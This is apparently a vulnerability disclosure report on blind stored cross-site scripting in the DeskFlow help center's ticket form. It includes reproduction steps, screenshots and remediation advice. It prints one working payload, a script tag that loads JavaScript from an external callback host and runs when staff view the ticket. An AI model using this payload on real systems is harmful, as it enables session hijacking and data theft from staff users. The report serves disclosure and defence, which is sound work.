## Title
Blind Stored XSS in DeskFlow Help Center

## Description
**Affected URL:** https://deskflow.pwnedbox.site/

The DeskFlow support ticket functionality fails to safely render stored user input from the **Your name**, **Subject**, and **Description** fields. According to the supplied test findings, submitted content executes JavaScript when a staff member opens the ticket in the administrative workspace. An external callback was reported as evidence of execution in the staff browser context.

## Steps to Reproduce
1. Navigate to https://deskflow.pwnedbox.site/request.php.
2. Complete the Email address field with valid test data.
3. Enter the authorized lab test payload into the Your name, Subject, and Description fields.
4. Submit the ticket using Send request.
5. Locate the request on the ticket tracking page.
6. Using an authorized staff account, open the submitted ticket in the staff workspace.
7. Verify the reported script execution using your own lab test evidence.

**Payload Used:**

```html
'"><script src=https://xss.report/c/yash0801></script>
```

## POC (Proof of Concept)

### Screenshot 1: Test Input Submitted Through the Support Form

<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/71d40dff-b399-42f0-957b-2961f989a05f" />

### Screenshot 2: Created Request on the Ticket Tracking Page

<img width="959" height="502" alt="image" src="https://github.com/user-attachments/assets/607e3324-ad7e-4580-95ca-c13426efd943" />

### Screenshot 3: Staff Workspace Authentication Screen

<img width="959" height="502" alt="image" src="https://github.com/user-attachments/assets/0ad65996-311e-42de-95bb-c4cd8dd80118" />

### Screenshot 4: Stored Ticket Content in the Staff Interface

<img width="959" height="504" alt="image" src="https://github.com/user-attachments/assets/70f78dd9-5146-4e33-9840-069342357b43" />
<img width="959" height="496" alt="image" src="https://github.com/user-attachments/assets/fa2b1b72-be69-4312-a8f3-b39af8a7fbf4" />

### Screenshot 5: Callback Activity Associated With DeskFlow

<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/53d8f904-8d6d-427d-99d1-1afaf33aca82" />

### Screenshot 6: Detailed Callback Evidence From the Lab Test

<img width="959" height="504" alt="image" src="https://github.com/user-attachments/assets/41cae945-fbbc-4546-9a09-97ddec41917c" />

## Impact
- Injected JavaScript may execute within an authenticated staff member's browser.
- Unauthorized operations may be possible within the permissions of the affected staff session.
- Sensitive page content and script-accessible browser storage may be exposed.

## Remediation
- Apply context-aware output encoding to all ticket fields before displaying them. For PHP HTML text contexts, use `htmlspecialchars()` with appropriate flags and UTF-8 encoding.
- Treat submitted ticket content as plain text. If HTML is required, use a maintained allowlist-based HTML sanitizer.
- Prevent executable markup and unsafe event handlers through safe rendering practices rather than blacklisting individual JavaScript methods.
- Use a WAF and a restrictive Content Security Policy as additional defensive layers, not replacements for secure output handling.
